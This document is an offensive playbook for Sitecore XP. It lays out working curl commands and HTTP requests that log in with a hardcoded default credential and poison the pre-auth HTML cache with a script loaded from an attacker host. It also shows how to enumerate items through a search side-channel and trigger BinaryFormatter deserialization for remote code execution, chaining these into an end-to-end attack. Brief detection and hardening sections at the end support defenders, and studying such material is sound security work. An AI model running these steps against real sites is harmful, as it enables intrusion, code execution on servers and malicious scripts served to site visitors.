# Sitecore Experience Platform — Field Playbook

Target baseline: Sitecore XP 10.4.1 rev. 011628. Vendor fixes: KB1003667, KB1003734 (June/July 2025). Assess CVE-2025-53691 (post-auth BinaryFormatter RCE), CVE-2025-53693 (pre-auth XAML → HTML cache write), CVE-2025-53694 (ItemService TotalCount side-channel), and CVE-2025-34509 (hardcoded ServicesAPI creds) independently — CVE ranges differ per product/version. Handler names, control IDs, permissions, and cache keys vary per deployment.

---

## Default ServicesAPI credential

When to use: Any XP10.1–10.4 install reachable over HTTP(S); the DACPAC seeds `sitecore\ServicesAPI` with password `b` and no roles, but the admin site accepts it because it carries no `database` attribute, producing a valid `.AspNet.Cookies` session.

Actions:

1. Confirm the credential works as an oracle (HTTPS only; 200 = success, 403 = failure):

```bash
curl -sk -o /dev/null -w '%{http_code}\n' -c sc.jar -H 'Content-Type: application/json' \
-d '{"domain":"sitecore","username":"ServicesAPI","password":"b"}' \
https://sitecore.target/sitecore/api/ssc/auth/login
```

2. Authenticate against the admin site, not the shell, and save the cookie jar (`/sitecore/admin/login.aspx`):

```bash
curl -sk -c sc.jar -o /dev/null -w '%{http_code}\n' \
-d 'username=ServicesAPI&password=b&domain=sitecore' \
https://sitecore.target/sitecore/admin/login.aspx
```

3. Reuse the jar against normally anonymous-blocked paths:

```bash
for p in /sitecore/shell /sitecore/admin /sitecore/App_Config; do
  code=$(curl -sk -b sc.jar -o /dev/null -w '%{http_code}' "https://sitecore.target$p")
  echo "$code $p"
done
```

Preconditions: default installer DACPAC not re-seeded; IIS authorization rules on `/sitecore/shell`, `/sitecore/admin`, `App_Config` deny anonymous. ItemService by default accepts loopback only — exposure on all interfaces is common but must be verified.

---

## Pre-auth XAML handler discovery

When to use: To confirm a pre-auth XAML event surface exists before attempting cache poisoning. The handler is registered in `web.config`.

Actions:

1. Probe the handler root:

```bash
curl -sk -o /dev/null -w '%{http_code}\n' https://sitecore.target/-/xaml/Sitecore.Shell.Xaml.WebControl
```

2. Confirm the shell XAML page is reachable pre-auth:

```bash
curl -sk -o /dev/null -w '%{http_code}\n' https://sitecore.target/-/xaml/Sitecore.Shell.Xaml.WebControl?sc_mode=normal
```

Preconditions: unpatched build; `/-/xaml/` reachable anonymously.

---

## Pre-auth HTML cache write via XAML AjaxScriptManager

When to use: Unpatched Sitecore with anonymous access to `/-/xaml/Sitecore.Shell.Xaml.WebControl`; yields arbitrary `HtmlCache` write without authentication.

Actions:

1. Locate the `xmlcontrol:GlobalHeader` client ID. `AjaxScriptManager.OnPreRender` reads `__SOURCE` (target control) and `__PARAMETERS` (`Method("arg1","arg2")`), then reflectively dispatches. `Sitecore.XmlControls.XmlControl` derives from `Sitecore.Web.UI.WebControl`, which passes the `ReflectionUtil.Filter` allow-list (`Sitecore.*`), so `Sitecore.Web.UI.WebControl` methods are callable by name. Default client ID is commonly `ctl00_ctl00_ctl05_ctl03` — confirm by inspecting the rendered XAML page.

2. Invoke the cache write. `WebControl.AddToCache(cacheKey, html)` calls `CacheManager.GetHtmlCache(Sitecore.Context.Site).SetHtml(cacheKey, html, timeout)`:

```http
POST /-/xaml/Sitecore.Shell.Xaml.WebControl HTTP/2
Host: target
Content-Type: application/x-www-form-urlencoded

__PARAMETERS=AddToCache("wat"," pwn ")&__SOURCE=ctl00_ctl00_ctl05_ctl03&__ISEVENT=1
```

3. Verify the write by requesting the poisoned key path (e.g. the `/layouts/...` key below).

Preconditions: pre-auth `/-/xaml/` reachability; XML control path present in the deployed XAML tree; `__ISEVENT=1` to route through the Ajax event branch.

---

## Cache key construction

When to use: You must produce an exact key string for `AddToCache`, otherwise the poisoned HTML is never served.

Key format:

| Element | Condition | Suffix |
|---|---|---|
| Base | `CachingID` if non-empty, else `CacheKey` | — |
| Language | always | `_#lang:<LANG>` |
| Data | `VaryByData` | `ResolveDataKeyPart()` |
| Device | `VaryByDevice` | `_#dev:<device>` |
| Login | `VaryByLogin` | `_#login:<True\|False>` |
| User | `VaryByUser` | `_#user:<username>` |
| Parameters | `VaryByParm` | `_#parm:<params>` |
| Query string | `VaryByQueryString` | `_#qs:<qs>` |
| Index | `ClearOnIndexUpdate` | `_#index` |

If the control is not cacheable, or the site has `CacheHtml` disabled, or `SkipCaching()` is true, the key is empty and the write is a no-op.

Actions:

1. Build the key for a known sublayout, matching all active vary-by dimensions:

```text
/layouts/Sample+Sublayout.ascx_%23lang:EN_%23login:False_%23qs:_%23index
```

2. Poison it with attacker HTML:

```http
POST /-/xaml/Sitecore.Shell.Xaml.WebControl HTTP/2
Host: target
Content-Type: application/x-www-form-urlencoded

__PARAMETERS=AddToCache("/layouts/Sample+Sublayout.ascx_%23lang:EN_%23login:False_%23qs:_%23index","<script src=//attacker/x.js></script>")&__SOURCE=ctl00_ctl00_ctl05_ctl03&__ISEVENT=1
```

Preconditions: the layout path exists and is rendered through a cacheable control with `CacheHtml` enabled on the site.

---

## Cacheable item enumeration via ItemService

When to use: ItemService is anonymously reachable, to derive exact cache keys (paths, cacheable flags, vary-by dimensions) instead of guessing.

Actions:

1. Probe exposure:

```bash
curl -sk -o /dev/null -w '%{http_code}\n' 'https://sitecore.target/sitecore/api/ssc/item'
```

404 with a Sitecore error body = exposed anonymously; 403 = blocked.

2. List cacheable components and flags:

```bash
curl -sk 'https://sitecore.target/sitecore/api/ssc/item/search?term=layouts&fields=&page=0&pagesize=100'
```

Inspect `Path`, `Cacheable`, `VaryByDevice`, `VaryByLogin`, `ClearOnIndexUpdate`.

3. Enumerate device names for `_#dev:` suffixes:

```bash
curl -sk 'https://sitecore.target/sitecore/api/ssc/item/search?term=_templatename:Device&fields=ItemName&page=0&pagesize=100'
```

Preconditions: anonymous ItemService, or a session with read access to layout items.

---

## TotalCount side-channel enumeration

When to use: ItemService rejects anonymous requests or impersonates a limited identity (e.g. ServicesAPI) returning empty `Results`; `TotalCount` may still reflect pre-ACL Solr hits, so item groups and IDs can be brute-forced from prefix wildcards.

Actions:

1. Send wildcard term queries and watch `TotalCount` converge:

```bash
curl -sk 'https://sitecore.target/sitecore/api/ssc/item/search?term=%2B_templatename:Device;%2B_group:a*&fields=&page=0&pagesize=100&includeStandardTemplateFields=true'
```

2. Narrow by extending the prefix — `a*` → `aa*` → `aa30d078ed1c47dd88ccef0b455a4cc1*` — until a single item is resolved.

3. Map internal content trees and device definitions the same way (item groups, layout paths).

Detection note: large `TotalCount` with an empty `Results` array is the tell.

---

## Post-auth BinaryFormatter deserialization via convertToRuntimeHtml

When to use: Authenticated session with Content Editor rights on an unpatched deployment; yields RCE as the Sitecore app-pool identity.

Sink: `Sitecore.Convert.Base64ToObject` decodes base64 and calls `new BinaryFormatter().Deserialize(new MemoryStream(b))`. It is reached through the `convertToRuntimeHtml` pipeline step `ConvertWebControls`, which selects an element with id `{iframeId}_inner`, reads its `value` attribute, and writes the deserialized string into the HTML.

Actions:

1. Generate a base64 payload that deserializes to a string, using ysoserial.net / YSoNet with the BinaryFormatter gadget (e.g. `ObjectDataProvider` / `ExpandedWrapper` / Json.NET) whose side effects execute on deserialization.

2. Open the Content Editor (session cookie required):

```bash
curl -sk -b sc.jar -c sc.jar -o /dev/null -w '%{http_code}\n' \
'https://sitecore.target/sitecore/shell/Applications/Content%20Editor.aspx'
```

3. Load the malicious HTML into the `EditHtml` session via the XAML event endpoint and capture the returned session handle:

```http
POST /sitecore/shell/-/xaml/Sitecore.Shell.Applications.ContentEditor.Dialogs.EditHtml.aspx
Content-Type: application/x-www-form-urlencoded

__PARAMETERS=edithtml:fix&...&ctl00$ctl00$ctl05$Html=
```

Response:

```json
{"command":"ShowModalDialog","value":"/sitecore/shell/-/xaml/Sitecore.Shell.Applications.ContentEditor.Dialogs.FixHtml.aspx?hdl=..."}
```

4. Trigger the deserialization by fetching the FixHtml page with the handle:

```bash
curl -sk -b sc.jar -o /dev/null -w '%{http_code}\n' \
'https://sitecore.target/sitecore/shell/-/xaml/Sitecore.Shell.Applications.ContentEditor.Dialogs.FixHtml.aspx?hdl=<HANDLE>'
```

Preconditions: patched? no. Requires an authenticated user with Content Editor rights and a valid `hdl` session handle; the `Html` field must contain the `<element id="..._inner" value="<base64>">` markup.

---

## End-to-end cache poisoning to RCE

When to use: Combining the above into a single unauthenticated-attacker, victim-assisted chain.

Actions:

1. Pre-auth: poison the HtmlCache entry for a layout with attacker-controlled JavaScript.
2. Victim (Content Editor) loads the poisoned page; the JS steers the browser through the FixHtml flow.
3. The FixHtml request deserializes the attacker base64 via `convertToRuntimeHtml` → `ConvertWebControls` → `BinaryFormatter` → RCE as the app pool identity.

---

## Detection

| Signal | Where |
|---|---|
| `__ISEVENT=1` with `__SOURCE` / `__PARAMETERS=AddToCache(...)` | `/-/xaml/Sitecore.Shell.Xaml.WebControl` request logs |
| Wildcard `/sitecore/api/ssc` queries, large `TotalCount`, empty `Results` | ItemService access logs |
| `EditHtml.aspx` immediately followed by `FixHtml.aspx?hdl=...`, large base64 in HTML fields | Shell access logs, WAF |
| Unusual `ServicesAPI` logins | `/sitecore/admin` and ItemService auth logs |

---

## Hardening

- Apply the Sitecore fix matching the deployed product and version; where compatibility allows, gate or disable unneeded pre-auth XAML handlers, strictly validate dispatched method names and parameters, and monitor/rate-limit `/-/xaml/` without disrupting editing workflows.
- Remove or replace `BinaryFormatter`; restrict access to `convertToRuntimeHtml` and enforce strict server-side validation of HTML editing flows.
- Restrict `/sitecore/api/ssc` to loopback or authenticated roles; avoid impersonation patterns that leak `TotalCount`-based side channels.
- Enforce MFA and least privilege for Content Editor accounts; tighten CSP to limit the impact of JS steering from cache poisoning.
- Rotate/remove the default `ServicesAPI` account password and confirm the admin site does not accept it.
